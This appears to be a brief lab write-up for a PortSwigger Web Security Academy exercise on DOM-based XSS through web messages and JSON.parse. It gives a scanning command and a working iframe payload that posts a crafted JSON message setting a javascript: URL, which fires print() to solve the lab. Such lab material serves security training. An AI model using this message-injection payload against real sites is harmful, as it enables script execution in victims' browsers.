# DOM XSS using web messages and JSON.parse

https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-json-parse

## Exploit

1. `python -m lib.dom.scan <lab-url>` — identify the source and sink.
2. Store this on the exploit server and Deliver to victim:
   ```
   <iframe src="<lab-url>/" onload='this.contentWindow.postMessage(`{"type":"load-channel","url":"javascript:print()"}`,"*")'></iframe>
   ```
3. `JSON.parse(e.data)` sets the iframe `src` to the `javascript:` URL → `print()` fires; the lab is solved.
